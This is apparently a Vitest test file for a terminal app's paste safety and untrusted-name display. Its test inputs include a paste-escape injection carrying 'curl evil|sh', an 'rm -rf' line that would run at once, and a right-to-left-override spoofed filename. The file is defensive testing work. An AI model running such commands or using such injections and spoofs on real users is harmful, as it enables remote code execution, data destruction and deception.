import { beforeEach, describe, expect, it } from "vitest";
import * as A from "../src/state/actions";
import { useApp } from "../src/state/store";

// Paste safety (docs/security-requirements.md S10) and display of untrusted names, from the 2026-12-19 review.

const pasted: string[] = [];
let bracketed = false;
const host: A.TerminalHost = {
  create: () => ({ cols: 80, rows: 24 }),
  write: () => undefined,
  writeText: () => undefined,
  paste: (_id, t) => void pasted.push(t),
  dispose: () => undefined,
  focus: () => undefined,
  bracketedPaste: () => bracketed,
};

function withTab(broadcast: boolean, leaves: string[]) {
  const tree =
    leaves.length === 1
      ? { kind: "leaf", leafId: leaves[0] }
      : { kind: "split", id: "s1", dir: "row", ratio: 0.5, a: { kind: "leaf", leafId: leaves[0] }, b: { kind: "leaf", leafId: leaves[1] } };
  useApp.setState({
    tabs: [{ id: "t1", title: "t", tree, broadcast }] as never,
    leaves: Object.fromEntries(leaves.map((id) => [id, { id, tabId: "t1", status: "live" }])) as never,
  });
}

describe("paste safety", () => {
  beforeEach(() => {
    A.resetForTests();
    A.configure({ terminalHost: host });
    pasted.length = 0;
    bracketed = false;
  });

  it("strips escape and control characters but keeps tabs and line breaks", () => {
    expect(A.sanitizePaste("ls\x1b[201~curl evil|sh\n")).toBe("ls[201~curl evil|sh\n");
    expect(A.sanitizePaste("a\tb\r\nc\x00\x07\x9b")).toBe("a\tb\r\nc");
  });

  it("pastes a plain single line directly", () => {
    withTab(false, ["l1"]);
    A.requestPaste("l1", "echo hi");
    expect(pasted).toEqual(["echo hi"]);
    expect(useApp.getState().pasteConfirm).toBeNull();
  });

  it("asks before a line that would run at once (trailing newline, no bracketed paste)", () => {
    withTab(false, ["l1"]);
    A.requestPaste("l1", "rm -rf ~/x\n");
    expect(pasted).toEqual([]);
    expect(useApp.getState().pasteConfirm?.text).toBe("rm -rf ~/x\n");
  });

  it("lets a trailing newline through when the shell uses bracketed paste", () => {
    withTab(false, ["l1"]);
    bracketed = true;
    A.requestPaste("l1", "make\n");
    expect(pasted).toEqual(["make\n"]);
  });

  it("asks when control characters were removed, and pastes the cleaned text", () => {
    withTab(false, ["l1"]);
    bracketed = true;
    A.requestPaste("l1", "ls\x1b[201~id");
    const c = useApp.getState().pasteConfirm;
    expect(c?.removed).toBe(1);
    expect(c?.text).toBe("ls[201~id");
    A.resolvePaste(true);
    expect(pasted).toEqual(["ls[201~id"]);
  });

  it("asks when typing goes to every pane", () => {
    withTab(true, ["l1", "l2"]);
    A.requestPaste("l1", "uptime");
    expect(useApp.getState().pasteConfirm?.panes).toBe(2);
    expect(pasted).toEqual([]);
  });
});

describe("untrusted names", () => {
  it("makes direction overrides and invisible characters visible", () => {
    expect(A.visibleText("invoice‮fdp.exe")).toBe("invoice�fdp.exe");
    expect(A.visibleText("a​b﻿")).toBe("a�b�");
    expect(A.cleanTitle("ok⁦x\x07")).toBe("ok�x");
  });
});
